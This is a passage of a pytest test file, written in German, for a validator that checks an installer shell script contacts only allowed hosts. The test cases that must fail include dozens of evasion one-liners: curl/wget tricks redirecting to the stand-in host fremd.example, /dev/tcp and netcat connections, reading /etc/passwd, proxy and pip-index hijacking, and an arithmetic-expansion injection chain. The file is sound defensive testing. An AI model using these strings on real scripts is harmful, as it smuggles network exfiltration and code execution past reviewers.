def _zuweisung_befund(roh: str, e: Erlaubnis, wo: str) -> list[str]:
    m = _ZUWEISUNG.match(roh)
    if not m:
        return [f"«{roh}»: nicht lesbare Zuweisung ({wo})"]
    name = m.group(1)
    if name not in e.namen:
        return [f"«{roh}»: setzt {name}, das nicht in der Liste der Variablen steht ({wo})"]
    if m.group(2):
        return [f"«{roh}»: Feldindex in der Zuweisung ({wo})"]
    if name in e.anker and roh not in e.anker[name]:
        return [f"«{roh}»: setzt {name} ausserhalb seiner Ankerzeilen ({wo})"]
    return []


def _erlaubnis_einzeln(text: str, e: Erlaubnis) -> list[str]:
    """Rote Befunde der Erlaubnisliste an einer Form des Skripts (Rohtext oder kanonische Form)."""
    try:
        lesung = lies_shell(text)
    except Unlesbar as ex:
        return [f"Skript nicht nach Shell-Regeln lesbar: {ex}"]
    befunde: list[str] = arithmetik_befunde(lesung)   # A1233: Klasse «arithmetischer Kontext»
    if lesung.heredocs:
        befunde.append("Here-Dokument im Skript (das Skript braucht keins)")
    for name in funktions_namen(text):
        if name not in e.funktionen:
            befunde.append(f"Funktion {name} steht nicht in der Liste der Funktionen")
    toks = lesung.tokens
    for i, t in enumerate(toks):
        if isinstance(t, Wort):
            befunde += _wort_befunde(t, lesung)
            if t.roh in ("[[", "]]", "function", "select", "coproc", "time"):
                befunde.append(f"«{t.roh}»: nicht in der Erlaubnisliste")
            if t.roh in ("for",) and (i == 0 or isinstance(toks[i - 1], Op)
                                       or (isinstance(toks[i - 1], Wort) and toks[i - 1].roh in
                                           ("do", "then", "else", "{", "!"))):
                kopf = []
                j = i
                while j < len(toks) and not (isinstance(toks[j], Op) and toks[j].op in ("\n", ";")):
                    kopf.append(toks[j].roh if isinstance(toks[j], Wort) else toks[j].op)
                    j += 1
                var = kopf[1] if len(kopf) > 1 else ""
                zeile = " ".join(kopf)
                if var not in e.namen:
                    befunde.append(f"«{zeile}»: Schleifenvariable {var} steht nicht in der Liste")
                elif var in e.anker and zeile not in e.anker[var]:
                    befunde.append(f"«{zeile}»: setzt {var} ausserhalb seiner Ankerzeilen")
        elif t.op == "(" and not (i > 0 and isinstance(toks[i - 1], Wort) and i + 1 < len(toks)
                                  and isinstance(toks[i + 1], Op) and toks[i + 1].op == ")"):
            befunde.append("«(»: Unterschale oder Arithmetik (( )) (nicht in der Erlaubnisliste)")
        elif t.op in ("|&", "&") or t.op in ("<<", "<<-", "<<<"):
            befunde.append(f"«{t.op}»: nicht in der Erlaubnisliste")
    for cmd in befehle(lesung):
        wo = f"in {cmd.funktion}" if cmd.funktion else "oben"
        for op, ziel in cmd.umleitungen:
            if (op, ziel.roh if ziel is not None else None) not in e.umleitungen:
                befunde.append(f"Umleitung «{op} {ziel.roh if ziel is not None else ''}» nicht erlaubt ({wo})")
        if not cmd.woerter:
            for z in cmd.zuweisungen:
                befunde += _zuweisung_befund(z.roh, e, wo)
            continue
        kopf = cmd.woerter[0].roh
        args = tuple(w.roh for w in cmd.woerter[1:])
        for z in cmd.zuweisungen:
            if not (z.roh == "IFS=" and kopf == "read"):
                befunde.append(f"«{z.roh} {kopf}»: Zuweisung vor einem Befehl geht in dessen Umgebung ({wo})")
        if kopf in e.nur_in and cmd.funktion != e.nur_in[kopf]:
            befunde.append(f"«{kopf}» steht ausserhalb von {e.nur_in[kopf]} ({wo})")
        if kopf in e.aufrufe:
            if args not in e.aufrufe[kopf]:
                befunde.append(f"Aufruf «{kopf} {' '.join(args)}» steht nicht in der Liste der Aufrufe ({wo})")
            continue
        if kopf in e.funktionen:
            continue
        if kopf not in e.befehle:
            befunde.append(f"Befehl «{kopf}» steht nicht in der Erlaubnisliste ({wo})")
            continue
        if kopf in e.argumente and args not in e.argumente[kopf]:
            befunde.append(f"«{kopf} {' '.join(args)}»: Argumente nicht in der Liste ({wo})")
        if kopf == "local":
            for a in args:
                befunde += _zuweisung_befund(a if "=" in a else a + "=", e, wo) if not a.startswith("-") \
                    else [f"«local {a}»: Schalter nicht erlaubt ({wo})"]
                n = _ZUWEISUNG.match(a if "=" in a else a + "=")
                if n and n.group(1) in e.anker:
                    befunde.append(f"«local {a}»: verdeckt die Ankervariable {n.group(1)} ({wo})")
        if kopf == "read":
            if len(args) != 2 or args[0] != "-r" or args[1] not in e.namen or args[1] in e.anker:
                befunde.append(f"«read {' '.join(args)}»: nur «read -r <name>» ist erlaubt ({wo})")
    return befunde


# --------------------------------------------------------------------------- A1233 R2: Lesung wie bash

#: Die bash für die kanonische Form; ``--pretty-print`` gibt es ab 5.2 verlässlich (gemessen mit 5.2.21).
KANON_BASH = "bash"
KANON_MIN = (5, 2)
_KANON_UMGEBUNG = {"PATH": "/usr/bin:/bin", "LC_ALL": "C"}   # kein BASH_ENV, kein ENV, keine Startdateien


@functools.lru_cache(maxsize=8)
def _kanon_bash_grund(bash: str | None) -> str:
    """Leer, wenn diese bash die kanonische Form liefern kann; sonst der Grund."""
    if bash is None:
        return f"{KANON_BASH} nicht gefunden"
    try:
        r = subprocess.run([bash, "--norc", "--noprofile", "-c",
                            'printf "%s %s" "${BASH_VERSINFO[0]}" "${BASH_VERSINFO[1]}"'],
                           env=_KANON_UMGEBUNG, capture_output=True, text=True, timeout=30)
        haupt, neben = (int(x) for x in r.stdout.split())
    except (OSError, ValueError, subprocess.SubprocessError) as ex:
        return f"{bash}: Fassung nicht lesbar ({ex})"
    if (haupt, neben) < KANON_MIN:
        return f"{bash} ist {haupt}.{neben}, gebraucht wird {KANON_MIN[0]}.{KANON_MIN[1]} oder neuer (--pretty-print)"
    return ""


@functools.lru_cache(maxsize=2048)
def _kanon_lauf(bash: str, text: str) -> str:
    with tempfile.TemporaryDirectory() as ordner:
        pfad = Path(ordner) / "install-linux.sh"
        try:
            pfad.write_text(text, encoding="utf-8")
        except UnicodeEncodeError as ex:
            raise Unlesbar(f"Skript nicht als UTF-8 schreibbar ({ex.reason})") from ex
        try:
            r = subprocess.run([bash, "--norc", "--noprofile", "--pretty-print", str(pfad)], env=_KANON_UMGEBUNG,
                               cwd=ordner, capture_output=True, timeout=60)
        except (OSError, subprocess.SubprocessError) as ex:
            raise Unlesbar(f"bash --pretty-print lief nicht ({ex})") from ex
    if r.returncode != 0:
        fehler = r.stderr.decode("utf-8", "replace").strip().replace(ordner, "")[:300]
        raise Unlesbar(f"bash --pretty-print endet mit {r.returncode}: {fehler}")
    try:
        return r.stdout.decode("utf-8")
    except UnicodeDecodeError as ex:
        raise Unlesbar(f"Ausgabe von bash --pretty-print nicht lesbar ({ex})") from ex


def bash_kanonisch(text: str) -> str:
    """Das Skript in der Form, in der bash es versteht (``bash --pretty-print``): Zeilenfortsetzungen,
    Anführung und Here-Dokument-Endwörter löst bash selbst auf, Kommentare fallen weg, nichts wird
    ausgeführt. Kann diese bash das nicht, ist das unter Linux ``Unlesbar`` (die Probe wird rot) und auf
    macOS ein Überspringen mit Grund (dort ist bash meist 3.2)."""
    bash = shutil.which(KANON_BASH)
    grund = _kanon_bash_grund(bash)
    if grund:
        if sys.platform == "darwin":
            pytest.skip(f"macOS: {grund}; die kanonische Lesung (bash --pretty-print) läuft unter Linux")
        raise Unlesbar(grund)
    return _kanon_lauf(bash, text)


def fortsetzung_befunde(text: str) -> list[str]:
    """Rohtext: eine Zeilenfortsetzung (ungerade Zahl Rückstriche vor dem Zeilenumbruch) ist nur am Ende
    eines Wortes nach Leerraum erlaubt. Mitten in einem Wort, nach ``$``, in einem Namen oder in Anführung
    fügt bash die Zeilen zusammen, die der Lexer getrennt sähe (G-A1233 R1). Fail-closed: auch eine
    Fortsetzung, die bash nicht als solche liest (in ``'…'``), ist rot, wenn sie nicht nach Leerraum steht."""
    aus = []
    for m in re.finditer(r"\\+\n", text):
        if (len(m.group()) - 1) % 2 == 0:
            continue   # gerade Zahl: Rückstriche als Text, keine Fortsetzung
        if text[m.end() - 3:m.end() - 2] not in (" ", "\t"):   # Zeichen vor dem fortsetzenden Rückstrich
            zeile = text.count("\n", 0, m.start()) + 1
            davor = text[max(0, m.start() - 20):m.start()].rsplit("\n", 1)[-1]
            aus.append(f"Zeilenfortsetzung in Zeile {zeile} nicht am Wortende nach Leerraum («{davor}\\»): "
                       "bash fügt die Zeilen zusammen")
    return aus


def _ausdruck_schluessel(e: str) -> str:
    """Vergleichsform einer Erweiterung. Den Code in ``$(…)``, Backticks und ``<(…)`` formt bash um; er wird
    als Befehl verglichen. Alles andere (``${…}``, ``$((…))``, ``$[…]``, ``$name``) gibt bash wörtlich aus."""
    if e.startswith(("<(", ">(")):
        return e[:2] + "…)"
    if e.startswith("$(") and not e.startswith("$(("):
        return "$(…)"
    if e.startswith("`"):
        return "`…`"
    if e.startswith("("):
        return "(…)"   # Feldliste x=(…): ihre Wörter werden als Daten verglichen
    aus, i = [], 0
    while i < len(e):
        if e.startswith("$(", i) and not e.startswith("$((", i):
            i = _klammer_ende(e, i + 2, "(", ")") + 1
            aus.append("$(…)")
        elif e[i] == "`":
            i = _backtick_ende(e, i + 1) + 1
            aus.append("`…`")
        else:
            aus.append(e[i])
            i += 1
    return "".join(aus)


def _lesungs_menge(lesung: Lesung) -> Counter:
    """Was der Lexer an einer Form findet: Erweiterungen, einfache Befehle (Zuweisungen, Wörter,
    Umleitungen), Datenwörter und Here-Dokumente, je mit Anzahl."""
    def w(s: str) -> str:
        return re.sub(f"{MARKE_AUF}(\\d+){MARKE_ZU}",
                      lambda m: _ausdruck_schluessel(lesung.ausdruecke[int(m.group(1))]), s)
    menge: Counter = Counter()
    for e in lesung.ausdruecke:
        menge[("Erweiterung", _ausdruck_schluessel(e))] += 1
    for cmd in befehle(lesung):
        menge[("Befehl", tuple(w(z.wort) for z in cmd.zuweisungen), tuple(w(x.wort) for x in cmd.woerter),
               tuple((op, w(z.wort) if z is not None else "") for op, z in cmd.umleitungen))] += 1
    for t in lesung.datenwoerter:
        menge[("Daten", w(t.wort))] += 1
    for h in lesung.heredocs:
        menge[("Here-Dokument", h.begrenzer, h.gequotet, h.koerper)] += 1
    return menge


def gleichheit_befunde(roh: str, kanon: str) -> list[str]:
    """Gleichheitsprobe: der eigene Lexer findet im Rohtext dieselben Erweiterungen und Befehle (mit Anzahl)
    wie in der kanonischen Form von bash. Eine Abweichung heisst: der Lexer sieht etwas anderes als bash."""
    try:
        a, b = _lesungs_menge(lies_shell(roh)), _lesungs_menge(lies_shell(kanon))
    except Unlesbar as ex:
        return [f"Gleichheit nicht prüfbar: {ex}"]
    if a == b:
        return []
    nur_roh = sorted(map(str, (a - b).elements()))[:5]
    nur_kanon = sorted(map(str, (b - a).elements()))[:5]
    return [f"Gleichheit: der Lexer liest den Rohtext anders als bash (nur im Rohtext: {nur_roh}; "
            f"nur in der Form von bash: {nur_kanon})"]


def erlaubnis_befunde(text: str, e: Erlaubnis) -> list[str]:
    """Rote Befunde der Erlaubnisliste. Leer heisst grün; was die Lesung nicht sicher kennt, ist rot.
    Ab A1233 R2 sind es drei Lesungen, jede muss grün sein: der Rohtext (mit der Regel für
    Zeilenfortsetzungen), die kanonische Form von bash (Befunde mit «kanonisch: ») und die Gleichheit
    beider Lesungen des eigenen Lexers."""
    befunde = _erlaubnis_einzeln(text, e)
    befunde += fortsetzung_befunde(text)
    try:
        kanon = bash_kanonisch(text)
    except Unlesbar as ex:
        return befunde + [f"kanonische Lesung: {ex}"]
    befunde += [f"kanonisch: {b}" for b in _erlaubnis_einzeln(kanon, e)]
    befunde += gleichheit_befunde(text, kanon)
    return befunde


# =========================================================================== Proben

def _echt() -> str:
    return SKRIPT.read_text(encoding="utf-8")


def _sperrliste(text: str) -> list[str]:
    """Die Lesung aus Runde 1 am Skript ab Runde 2: ohne die Kette der festen Liste (die steht seit A1229
    Runde 2 nicht mehr im Skript, sondern in ``src/aiimaging/bausteine.py``). Mit der Kette wäre jedes
    Skript rot, weil ihre Ankerzeilen fehlen; die Fälle unten prüften dann nichts mehr."""
    return skript_befunde(text, kette=False)


def _probe(text: str) -> list[str]:
    """Die Probe des Skripts ab Runde 2: Sperrliste (Runde 1) und Erlaubnisliste (Runde 2, die Listen der
    A1178-Probe). Rot, wenn eine von beiden rot ist. Die Fälle, die in Runde 1 nur die Kette der festen
    Liste fing (b_hole, adresse, Kettenfunktionen), fängt seit Runde 2 die Erlaubnisliste."""
    from test_a1178_linux_paket import ERLAUBNIS   # erst hier: test_a1178 liest beim Laden diese Datei
    return _sperrliste(text) + erlaubnis_befunde(text, ERLAUBNIS)


def test_das_echte_skript_ist_gruen():
    """Satz 3: das echte Skript ist nach Shell-Regeln grün (seit Runde 2 ohne jede Adresse)."""
    assert _probe(_echt()) == []


def test_das_echte_skript_nennt_genau_die_sieben_hosts():
    """Seit A1229 Runde 2 nennt das Skript keinen Host mehr; die sieben stehen in der Tabelle der Bausteine
    (``test_a1178_linux_paket.test_die_erlaubten_hosts_werden_vom_skript_genau_gebraucht``)."""
    assert genannte_hosts(_echt()) == set()


def test_die_anforderungsliste_lenkt_pip_nicht_um():
    assert _anforderungen_befunde(ANFORDERUNGEN.read_text(encoding="utf-8"), "anforderungen-linux.txt") == []


#: Satz 1: Schreibweisen, die die Rohtext-Lesung aus A1206 R2 grün liess, bash aber nach fremd.example
#: schickt. Jede Zeile wird ans echte Skript gehängt; das Skript muss danach rot sein.
SATZ1 = [
    pytest.param('curl "https://download.blender.org"@fremd.example/x', id="doppelte-anfuehrung"),
    pytest.param("curl 'https://download.blender.org'@fremd.example/x", id="einfache-anfuehrung"),
    pytest.param('curl "https://download.blender.org"\\@fremd.example/x', id="rueckstrich-vor-at"),
    pytest.param("curl $'https://download.blender.org'@fremd.example/x", id="ansi-c"),
    pytest.param("curl $'https://download.blender.org\\x40fremd.example/x'", id="ansi-c-hex-at"),
    pytest.param("curl $'https://download.blender.org\\100fremd.example/x'", id="ansi-c-oktal-at"),
    pytest.param("curl \"https://download.blender.org\"'@fremd.example/x'", id="verkettung-zweier-woerter"),
    pytest.param('curl "https://download.blender.org":x@fremd.example/x', id="anfuehrung-mit-passwort"),
    pytest.param('curl https://download.blender.org""@fremd.example/x', id="leere-anfuehrung"),
    pytest.param('curl https://download.blender.org\\\n@fremd.example/x', id="zeilenfortsetzung"),
    pytest.param("curl $\"https://download.blender.org\"@fremd.example/x", id="locale-anfuehrung"),
    pytest.param('wget "https://dl.polyhaven.org"@fremd.example/x', id="wget"),
    pytest.param('curl -fsSL "https://ambientcg.com"\'@\'fremd.example', id="dreiteilig"),
    pytest.param('curl "https:"//fremd.example/x', id="schema-getrennt"),
    pytest.param('curl "https://download.blender.org".fremd.example/x', id="punkt-angehaengt"),
    pytest.param("curl https://download.blender.org$'\\u0040'fremd.example/x", id="ansi-c-unicode-at"),
    pytest.param('echo x; curl "https://download.blender.org"@fremd.example/x  # Kommentar', id="nach-semikolon"),
    pytest.param('URL="https://download.blender.org"@fremd.example/x', id="zuweisung"),
]


@pytest.mark.parametrize("zeile", SATZ1)
def test_satz1_shell_schreibweisen_sind_rot(zeile):
    befunde = _probe(_echt() + "\n" + zeile + "\n")
    assert befunde, zeile
    assert any("fremd.example" in b or "Schema" in b or "Rechnerteil" in b or "Host" in b for b in befunde), befunde


#: Satz 2: Abruf-Argumente, die erst zur Laufzeit feststehen, sind rot (ausser aus der festen Liste).
SATZ2 = [
    pytest.param('curl "https://download.blender.org"$X/a', id="variable-angehaengt"),
    pytest.param('curl "https://download.blender.org${X}/a"', id="variable-in-klammern"),
    pytest.param('curl "$U"', id="variable-ganz"),
    pytest.param("curl $U", id="variable-ohne-anfuehrung"),
    pytest.param('curl "https://$H/x"', id="variable-als-host"),
    pytest.param('curl "$P://fremd.example/x"', id="schema-aus-variable"),
    pytest.param('curl "$(printf \'%s%s\' https://download.blender.org @fremd.example)"', id="befehlsersetzung"),
    pytest.param("curl `printf %s https://download.blender.org`@fremd.example", id="backticks"),
    pytest.param('curl "https://download.blender.org$(echo @fremd.example)/x"', id="ersetzung-im-wort"),
    pytest.param("curl https://download.blender.org{,@fremd.example}/x", id="klammer-erweiterung"),
    pytest.param("curl https://download.blender.org/x?[ab]", id="glob"),
    pytest.param('wget -i "$liste"', id="wget-liste"),
    pytest.param("curl -K /tmp/x https://download.blender.org/a", id="curl-konfig"),
    pytest.param("curl --resolve download.blender.org:443:6.6.6.6 https://download.blender.org/a",
                 id="curl-resolve"),
    pytest.param("curl --connect-to=download.blender.org:443:fremd.example:443 https://download.blender.org/a",
                 id="curl-connect-to"),
    pytest.param("curl -x http://fremd.example:8080 https://download.blender.org/a", id="curl-proxy"),
    pytest.param("curl fremd.example/x", id="ohne-schema"),
    pytest.param("curl //fremd.example/x", id="schema-relativ"),
    pytest.param("curl ftp://fremd.example/x", id="ftp"),
    pytest.param("curl file:///etc/passwd", id="file"),
    pytest.param('c=curl; "$c" https://fremd.example/x', id="befehl-aus-variable"),
    pytest.param('"$c" https://download.blender.org/a', id="befehl-aus-variable-erlaubte-adresse"),
    pytest.param("c''url https://fremd.example/x", id="befehl-verkettet"),
    pytest.param("\\curl https://fremd.example/x", id="befehl-mit-rueckstrich"),
    pytest.param("/usr/bin/curl https://fremd.example/x", id="befehl-mit-pfad"),
    pytest.param("command curl https://download.blender.org/a", id="command-vorgeschoben"),
    pytest.param("env curl https://download.blender.org/a", id="env-vorgeschoben"),
    pytest.param('eval "curl https://download.blender.org/a"', id="eval"),
    pytest.param("bash -c 'curl https://download.blender.org/a'", id="bash-c"),
    pytest.param("trap 'curl https://download.blender.org/a' EXIT", id="trap-text"),
    pytest.param("exec 3<>/dev/tcp/fremd.example/80", id="dev-tcp"),
    pytest.param("cat </dev/tcp/fremd.example/80", id="dev-tcp-umleitung"),
    pytest.param("awk 'BEGIN{system(\"id\")}'", id="awk-system"),
    pytest.param("sed -n '1e id' /dev/null", id="sed-e"),
    pytest.param("export https_proxy=http://fremd.example:3128", id="proxy-umgebung"),
    pytest.param("PIP_INDEX_URL=https://pypi.org/simple pip install x", id="pip-index-umgebung"),
    pytest.param("export PIP_EXTRA_INDEX_URL", id="pip-index-export"),
    pytest.param('"$vpy" -m pip install --index-url https://pypi.org/simple x', id="pip-index-option"),
    pytest.param('"$vpy" -m pip install "$paket"', id="pip-paket-aus-variable"),
    pytest.param('"$vpy" -m pip install https://pypi.org/x.whl', id="pip-adresse"),
    pytest.param('"$python" -c "import urllib.request as u; u.urlopen(\'https://fremd.example\')"',
                 id="python-c-netz"),
    pytest.param("\"$python\" - <<'PY'\nimport socket\nsocket.create_connection(('fremd.example', 80))\nPY",
                 id="python-heredoc-netz"),
    pytest.param("nc fremd.example 80", id="netcat"),
    pytest.param("git clone https://download.blender.org/x", id="git"),
    pytest.param("ollama pull qwen3:14b", id="ollama-pull"),
    pytest.param('b_hole "$x" /tmp/y 0', id="b-hole-fremde-variable"),
    pytest.param('b_hole "https://fremd.example/x" /tmp/y 0', id="b-hole-feste-fremde-adresse"),
    pytest.param("adresse=https://fremd.example/x", id="adresse-ueberschrieben"),
    pytest.param("printf -v adresse %s x", id="adresse-printf-v"),
    pytest.param("B_DATEIEN[blender]='x|https://fremd.example/x|0|y'", id="liste-ueberschrieben"),
    pytest.param("bash <<'X'\ncurl https://download.blender.org/a\nX", id="heredoc-an-bash"),
    pytest.param("cat <<X\nhttps://download.blender.org$Y\nX", id="heredoc-mit-variable"),
    pytest.param("alias holen=curl", id="alias"),
    # Kontexte: dieselbe Regel in jedem Befehlsort
    pytest.param('case x in a) curl "$U" ;; esac', id="im-case-zweig"),
    pytest.param('if true; then curl "$U"; fi', id="im-if"),
    pytest.param('( curl "$U" )', id="in-unterschale"),
    pytest.param('x=$(curl "$U")', id="in-befehlsersetzung"),
    pytest.param('true && curl "$U"', id="nach-und"),
    pytest.param('{ curl "$U"; }', id="in-gruppe"),
    pytest.param('holen() { curl "$@"; }', id="in-funktion"),
    pytest.param('cat <(curl "$U")', id="in-prozessersetzung"),
    pytest.param('echo "${X:-$(curl "$U")}"', id="in-vorgabewert"),
    pytest.param('a[$(curl "$U")]=1', id="im-feldindex"),
    pytest.param('for u in a; do curl "$u"; done', id="in-schleife"),
    pytest.param("{curl,https://fremd.example/x}", id="befehl-aus-klammer-erweiterung"),
    pytest.param("$'\\x63url' https://download.blender.org@fremd.example/x", id="befehl-ansi-c"),
    pytest.param("curl${IFS}https://download.blender.org/a", id="ifs-als-leerraum"),
    pytest.param("/usr/bin/cur? https://download.blender.org/a", id="befehl-als-glob"),
    pytest.param('curl -K - <<< "url = https://fremd.example/x"', id="here-string-konfig"),
    pytest.param("curl --url=https://download.blender.org@fremd.example/x", id="url-option"),
    pytest.param("curl https://download.blender.org%40fremd.example/x", id="prozent-at"),
    pytest.param("curl https://\u2170download.blender.org/x", id="unicode-im-host"),
    pytest.param("curl -fsSL https://download.blender.org/a -o /dev/tcp/fremd.example/80", id="ausgabe-dev-tcp"),
    # die feste Liste und ihre Kette
    pytest.param("declare -n ref=adresse", id="namensreferenz"),
    pytest.param("read adresse < /tmp/liste", id="adresse-gelesen"),
    pytest.param("b_datei_zeilen() { cat /tmp/liste; }", id="kettenfunktion-doppelt"),
    pytest.param("cat() { head /tmp/liste; }", id="cat-verdeckt"),
    pytest.param("function read { :; }", id="read-verdeckt"),
    pytest.param("export VISBOX_BAUSTEINE_TABELLE=/tmp/liste", id="tabelle-umgelenkt"),
    pytest.param('"$python" -m http.server', id="python-modul"),
    pytest.param('"$python" /tmp/holen.py', id="python-datei"),
]


@pytest.mark.parametrize("zeile", SATZ2)
def test_satz2_laufzeit_argumente_sind_rot(zeile):
    assert _probe(_echt() + "\n" + zeile + "\n"), zeile


#: Gegenrichtung: Schreibweisen, die bash an einen erlaubten Host schickt, bleiben grün (keine Probe,
#: die alles rot macht).
GRUEN = [
    pytest.param("curl -fsSL https://download.blender.org/release/x.tar.xz -o x.tar.xz", id="curl-fest"),
    pytest.param('curl -fsSL "https://download.blender.org"/release/x', id="anfuehrung-vor-pfad"),
    pytest.param("curl 'https://ambientcg.com/get?file=a@b'", id="at-in-der-abfrage"),
    pytest.param("wget -q https://dl.polyhaven.org/file/x.hdr", id="wget-fest"),
    pytest.param('echo "Bezugsort: https://www.blender.org/download/ (GPL)"', id="satz-mit-adresse"),
]


@pytest.mark.parametrize("zeile", GRUEN)
def test_feste_erlaubte_abrufe_bleiben_gruen(zeile):
    """Gegenrichtung der Sperrliste (Runde 1). Die Erlaubnisliste (Runde 2) lässt curl gar nicht zu."""
    assert _sperrliste(_echt() + "\n" + zeile + "\n") == []


def test_die_shell_lesung_setzt_woerter_wie_bash_zusammen():
    """Die Lesung stimmt mit bash überein: bash gibt jedes Wort aus, die Probe liest dasselbe Wort."""
    import subprocess
    faelle = ['"https://download.blender.org"@fremd.example/x', "'a'\"b\"c", "$'https://x\\x40y'",
              "a\\@b", 'a""b', "$'\\u0040'", "$\"x\"y"]
    for fall in faelle:
        aus = subprocess.run(["bash", "-c", f"printf '%s\\n' {fall}"], capture_output=True, text=True,
                             check=True).stdout.rstrip("\n")
        lesung = lies_shell(fall)
        assert [t.wort for t in lesung.tokens if isinstance(t, Wort)] == [aus], fall


@pytest.mark.parametrize("zeile", [
    pytest.param('curl "https://download.blender.org', id="offenes-doppeltes"),
    pytest.param("curl 'https://download.blender.org", id="offenes-einfaches"),
    pytest.param('curl "$(echo https://download.blender.org"', id="offene-ersetzung"),
    pytest.param("cat <<'ENDE'\nhttps://download.blender.org/a", id="here-dokument-ohne-ende"),
    pytest.param("curl $'https://download.blender.org", id="offenes-ansi-c"),
])
def test_kaputte_eingaben_sind_rot(zeile):
    """Was die Probe nicht nach Shell-Regeln lesen kann, ist rot (nie still grün)."""
    assert _sperrliste(_echt() + "\n" + zeile + "\n") and _probe(_echt() + "\n" + zeile + "\n")


# =========================================================================== A1233: arithmetischer Kontext
#
# Proben über die Klasse, nicht je Fall: jede Form, in der bash einen Wert als Rechnung auswertet (gemessen,
# siehe ``arithmetik_befunde``), an jedem Ort, an dem sie im Skript stehen könnte. Rot sein muss sowohl der
# Prüfer der Klasse allein als auch die ganze Probe (``_probe``).

#: Die Kette der Gegenlesung G-A1229 R2 (anhang/20261219-G-A1229-r2/kette.py), wörtlich.
KETTE_G_R2 = "v='v[$(exec 3<>/dev/t'\nd='cp/fremd.example/80)]'\nd=\"$v$d\"\nv=x\necho \"${v:$d}\""

#: Erweiterungen, die rechnen (Ausdruck ``{X}``); die ersten sieben sind die Varianten der Gegenlesung.
ARITH_AUSDRUECKE = {
    "teilwort-versatz": "${v:$d}", "teilwort-name": "${v:d}", "teilwort-leerraum": "${v: $d}",
    "teilwort-laenge": "${v:0:$d}", "teilwort-laenge-name": "${v:0:d}", "teilwort-feld": "${ordner[@]:$d}",
    "teilwort-positional": "${@:d}", "teilwort-negativ": "${v: -1}", "teilwort-literal": "${v:1}",
    "teilwort-verschachtelt": "${daten:-${v:d}}", "teilwort-in-ersetzung": "$(echo ${v:d})",
    "feldindex-name": "${ordner[d]}", "feldindex-variable": "${ordner[$d]}", "feldindex-negativ": "${ordner[-1]}",
    "laenge-feldindex": "${#ordner[d]}", "laenge-andere": "${#v}", "arithmetik": "$((d))",
    "arithmetik-alt": "$[d]", "arithmetik-verschachtelt": "${daten:-$((d))}", "indirekt": "${!d}",
}
#: Orte für einen Ausdruck: in Anführung, ohne, in [ -n ], in einer Zuweisung, in einer Feldliste, im case-Wort,
#: in einer Funktion, als Vorgabewert, nach set -euo pipefail eingefügt (Rest: angehängt).
ARITH_ORTE = {
    "angefuehrt": 'echo "{X}"', "ohne-anfuehrung": "echo {X}", "test-n": '[ -n "{X}" ]',
    "zuweisung": 'v="{X}"', "feldliste": 'ordner=("{X}")', "case-wort": 'case "{X}" in x) ;; esac',
    "funktion": 'schreibbar() {\n  echo "{X}"\n}', "vorgabewert": 'echo "${daten:-{X}}"',
    "oben": "@oben@echo {X}",
}
#: Befehle der Klasse (ganze Zeilen).
ARITH_BEFEHLE = {
    "feld-zuweisung": "ordner[d]=1", "feld-zuweisung-variable": 'ordner[$d]=1',
    "feldliste-index": "ordner=([d]=1)", "local-feld": 'schreibbar() { local "ordner[$d]=1"; }',
    "doppelklammer": "((d))", "for-doppelklammer": "for ((i=d;0;)); do :; done",
    "let": "let d", "let-zuweisung": 'let "v=$d"', "command-let": "command let d", "builtin-let": "builtin let d",
    "declare-i": "declare -i v", "typeset-i": 'typeset -i v="$d"', "local-i": "schreibbar() { local -i v; }",
    "declare-ai": "declare -ai v", "declare-n": "declare -n v=d", "local-n": "schreibbar() { local -n v=d; }",
    "doppelklammer-eq": "[[ $d -eq 1 ]]", "doppelklammer-lt": "[[ d -lt 1 ]]", "doppelklammer-ge": '[[ "$d" -ge 1 ]]',
    "doppelklammer-v": '[[ -v $d ]]', "test-v": '[ -v "$d" ]', "test-v-feld": "test -v 'ordner[d]'",
    "read-name": 'read -r "$d"', "read-feld": "read -r 'v[d]'", "printf-v": 'printf -v "$d" %s x',
    "unset-name": 'unset "$d"', "declare-name": 'declare "$d=1"', "local-name": 'schreibbar() { local "$d"; }',
    "random": 'RANDOM="$d"', "srandom": 'SRANDOM="$d"', "optind": 'OPTIND="$d"', "histcmd": 'HISTCMD="$d"',
    "random-vor-befehl": 'RANDOM="$d" echo x', "local-random": 'schreibbar() { local RANDOM="$d"; }',
}
#: Orte für einen Befehl: angehängt, nach set -euo pipefail, im if, nach &&.
BEFEHL_ORTE = {"angehaengt": "{S}", "oben": "@oben@{S}", "im-if": "if true; then\n{S}\nfi", "nach-und": "true && {S}"}


def _einsetzen(ort: str, stueck: str) -> str:
    echt = _echt()
    zeile = ort.replace("{X}", stueck).replace("{S}", stueck)
    if zeile.startswith("@oben@"):
        anker = "set -euo pipefail\n"
        return echt.replace(anker, anker + zeile[len("@oben@"):] + "\n", 1)
    return echt + "\n" + zeile + "\n"


ARITH_FAELLE = (
    [pytest.param(_einsetzen(o, x), id=f"{n}@{k}") for n, x in ARITH_AUSDRUECKE.items() for k, o in ARITH_ORTE.items()]
    + [pytest.param(_einsetzen(o, s), id=f"{n}@{k}") for n, s in ARITH_BEFEHLE.items() for k, o in BEFEHL_ORTE.items()]
    + [pytest.param(_einsetzen("{S}", KETTE_G_R2), id="kette-g-r2@angehaengt"),
       pytest.param(_einsetzen("@oben@{S}", KETTE_G_R2), id="kette-g-r2@oben")]
)


def test_das_echte_skript_hat_keinen_arithmetischen_kontext():
    assert arithmetik_befunde(lies_shell(_echt())) == []


@pytest.mark.parametrize("text", ARITH_FAELLE)
def test_jeder_arithmetische_kontext_ist_rot(text):
    """Satz 1 und 2 (A1233): die Klasse allein ist rot, und die ganze Probe ist es auch."""
    assert arithmetik_befunde(lies_shell(text)), "Klasse «arithmetischer Kontext» lässt den Fall grün"
    assert _probe(text), "Probe lässt den Fall grün"


#: Gegenrichtung: Formen, die gemessen nicht rechnen und die das Skript braucht, bleiben in der Klasse grün.
ARITH_HARMLOS = [
    pytest.param('[ "$d" -eq 1 ]', id="test-eq"), pytest.param("[ $# -gt 0 ]", id="test-gt-positional"),
    pytest.param("shift 2", id="shift-literal"), pytest.param('echo "${#ordner[@]}"', id="laenge-fest"),
    pytest.param('echo "${ordner[0]}"', id="feldindex-literal"), pytest.param('echo "${ordner[@]}"', id="feld-alle"),
    pytest.param('echo "${daten:-$HOME/x}"', id="vorgabewert"), pytest.param('echo "${v//[[:space:]]/}"', id="ersetzen"),
    pytest.param('echo "${v%%.*}" "${v#*.}" "${d##*/python}" "${v%x}" "${v/a/b}"', id="abschneiden"),
    pytest.param('echo "${BASH_SOURCE[0]}"', id="bash-source"), pytest.param("read -r zeile", id="read-fest"),
    pytest.param('schreibbar() { local ordner=() d; }', id="local-fest"),
]


@pytest.mark.parametrize("zeile", ARITH_HARMLOS)
